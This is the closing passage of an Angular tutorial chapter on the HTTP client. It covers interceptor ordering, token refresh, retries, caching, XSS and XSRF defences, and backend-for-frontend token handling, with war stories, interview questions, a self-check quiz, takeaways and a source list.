> **Production war story:** *The tracking that disappeared.* After QuickCart's upgrade to v22, Suresh sees that records of browser calls almost vanish from Application Insights. Years ago, the browser library had been set up to watch XHR with fetch watching turned off, and Angular now uses fetch by default. There was no error; the data just stopped. **Lesson:** after you change the HTTP backend, check the monitoring settings and the network tab. QuickCart's own `traceparent` interceptor kept traces joined the whole time. That is a good reason to own the first step yourself.

> **Production war story:** *The cache that showed someone else's account.* During a holiday sale, a large online game shop was fighting a flood of traffic. It changed its cache settings. Account pages with other people's details were shown to the wrong visitors. **Lesson:** never cache personal data in a shared layer. In Angular server rendering, filter personal endpoints out of the transfer cache. Mark personal HTML `private, no-store`.

## Interview corner

Practise the second question with a pen. Draw twenty requests and one refresh, and the answer is almost there.

**Q: In what order do functional interceptors run?**
They run in array order on the way out, and in reverse order on the way back. Things that wrap everything go first. Things done on each try (auth) go last, so retries get new tokens. More in the [Tier 2 bank](#ng-interview-tier2).

**Q: Twenty requests get a 401 at once. How do you avoid twenty refreshes?**
Keep one running refresh observable (`shareReplay` with `refCount: false`, cleared in `finalize`) for every caller. Send the requests again through `next()` with the new token. Compare tokens to handle late answers, and sign the user out if the refresh fails. This is a popular live coding task: see the [practical bank](#ng-interview-practical).

**Q: Where should a single-page app keep tokens?**
The best answer is nowhere in the browser. A BFF keeps them on the server. The browser holds an `HttpOnly`, `Secure`, `SameSite` cookie, protected by XSRF tokens. If that is not possible, use code flow with PKCE and short-lived access tokens in memory, never `localStorage`. See the [Tier 3 bank](#ng-interview-tier3).

**Q: Does Angular protect you from XSS automatically?**
Mostly yes. Interpolation escapes, and HTML, URL and resource URL bindings are sanitised according to their context. But `bypassSecurityTrust...` turns this off, and `nativeElement.innerHTML`, `Renderer2.setProperty` and widgets from other companies skip it. Add cleaning on the server, CSP and Trusted Types. See the [Tier 1 bank](#ng-interview-tier1).

**Q: When is it safe to retry an HTTP request?**
When the method is idempotent (or has an idempotency key) *and* the failure is probably temporary. Use exponential backoff with jitter, respect `Retry-After`, limit the number of tries, and retry in one layer only.

## Check your understanding

1. Interceptors are registered as `[correlation, error, cache, retry, auth]`. Which one sees the response first on the way back, and why does that matter for retries?

<details><summary>Answer</summary>

`auth`, because it is closest to the network. Each retry subscribes again below `retry`, so `auth` runs again and adds the newest token.

</details>

2. Fourteen requests get a 401 at once in one tab. How many refresh calls does QuickCart's code make, and what changes with two tabs?

<details><summary>Answer</summary>

One for each tab. With two tabs, two refreshes compete with the same cookie that changes on each use, and reuse detection can end the session. Coordinate with a Web Lock, or use the BFF.

</details>

3. A `POST /api/orders` times out on Radha's train. Should the retry interceptor resend it?

<details><summary>Answer</summary>

No. The order may already exist. Only idempotent methods are retried here. A write needs an idempotency key and a retry on purpose where the call is made.

</details>

4. A server answers `429` with `Retry-After: 120`. What does QuickCart's retry interceptor do?

<details><summary>Answer</summary>

It gives up and does not retry early, because 120 seconds is more than its 5-second limit. The error interceptor shows a message with a reference.

</details>

5. Which would you choose for Admin: tokens in memory with single-flight refresh, or a BFF? Why?

<details><summary>Answer</summary>

The BFF. Admin has a server to run it, tokens never reach the browser, there is no CORS, and Angular's XSRF support works with no extra setup.

</details>

6. Admin has strict XSRF tokens and `SameSite=Lax`. A stored XSS lands in a listing. Is the refund endpoint safe?

<details><summary>Answer</summary>

No. A script on your own origin can read the `XSRF-TOKEN` cookie and send the header. Fix the injection. CSP and Trusted Types limit the damage.

</details>

## Key takeaways

1. **One chain, one array.** Interceptors run in array order on the way out and in reverse on the way back. The order is part of the design.
2. **Fetch is the v22 default.** Delete `withFetch()`, and use `withXhr()` only for upload progress.
3. **`HttpContextToken` is the setting for one request** that never leaves the browser.
4. **Refresh tokens with single-flight**, and handle late answers and failure.
5. **Errors need names and numbers**: one `ApiError` type, and a trace reference for every user.
6. **Start the trace in the browser** with `traceparent`, only to your own URLs.
7. **Retry only what is safe to repeat**, with backoff, jitter, timeouts and one retry layer.
8. **Cache on purpose**, and keep personal data out of shared caches and the transfer cache.
9. **Angular sanitises; do not switch it off.** Clean on the server too, then add CSP and Trusted Types.
10. **XSRF tokens protect cookies, and XSS beats XSRF protection.** Fix injection first.
11. **The best token is one that the browser never holds.** Use a BFF by default, and MSAL Angular when there is no server.

Next: the HTTP layer is solid. But the cart badge says 2, the cart page says 3 and the mini-cart says 1. Go to [Chapter 10: State management architecture](#ng-state).

## Next steps

- [Chapter 6 · RxJS mastery and signal interop](#ng-rxjs)
- [Chapter 10 · State management architecture](#ng-state)
- [Chapter 16 · Deploying Angular to Azure](#ng-azure-deploy)

## Sources

- angular.dev, **HTTP client** guide (setup, requests, interceptors, testing): https://angular.dev/guide/http
- angular.dev, **Interceptors**: https://angular.dev/guide/http/interceptors
- angular.dev, **Security** (sanitisation, CSP, Trusted Types, XSRF): https://angular.dev/best-practices/security
- angular.dev, **Hydration** (HTTP transfer cache): https://angular.dev/guide/hydration
- angular.dev, **Server-side and hybrid rendering**: https://angular.dev/guide/ssr
- Angular blog (v22 release notes): https://blog.angular.dev/
- RxJS documentation (`retry`, `timeout`, `shareReplay`, `share`): https://rxjs.dev/
- IETF, **RFC 9457 Problem Details for HTTP APIs**: https://www.rfc-editor.org/rfc/rfc9457
- IETF, **RFC 7636 PKCE**: https://www.rfc-editor.org/rfc/rfc7636
- IETF, **RFC 9700 OAuth 2.0 Security Best Current Practice**: https://www.rfc-editor.org/rfc/rfc9700
- IETF, **OAuth 2.0 for Browser-Based Applications** (draft): https://datatracker.ietf.org/doc/draft-ietf-oauth-browser-based-apps/
- W3C, **Trace Context**: https://www.w3.org/TR/trace-context/
- MDN, **Content Security Policy**: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
- MDN, **Trusted Types API**: https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API
- MDN, **CORS**: https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
- MDN, **Set-Cookie** (`HttpOnly`, `Secure`, `SameSite`): https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie
- OWASP, **CSRF Prevention Cheat Sheet**: https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- OWASP, **XSS Prevention Cheat Sheet**: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- Microsoft Learn, **Prevent CSRF attacks in ASP.NET Core**: https://learn.microsoft.com/aspnet/core/security/anti-request-forgery
- Microsoft Learn, **Handle errors in ASP.NET Core APIs** (ProblemDetails): https://learn.microsoft.com/aspnet/core/web-api/handle-errors
- Microsoft Learn, **Microsoft identity platform**: https://learn.microsoft.com/entra/identity-platform/
- MSAL for JavaScript (MSAL Browser and MSAL Angular): https://github.com/AzureAD/microsoft-authentication-library-for-js
- Microsoft Learn, **Application Insights JavaScript SDK**: https://learn.microsoft.com/azure/azure-monitor/app/javascript-sdk
- Microsoft Learn, **Configure Azure Static Web Apps**: https://learn.microsoft.com/azure/static-web-apps/configuration
- AWS Architecture Blog, **Exponential Backoff and Jitter**: https://aws.amazon.com/blogs/architecture/exponential-backoff-and-jitter/
- npm Docs, **npm audit** and **npm ci**: https://docs.npmjs.com/cli/commands/npm-audit and https://docs.npmjs.com/cli/commands/npm-ci
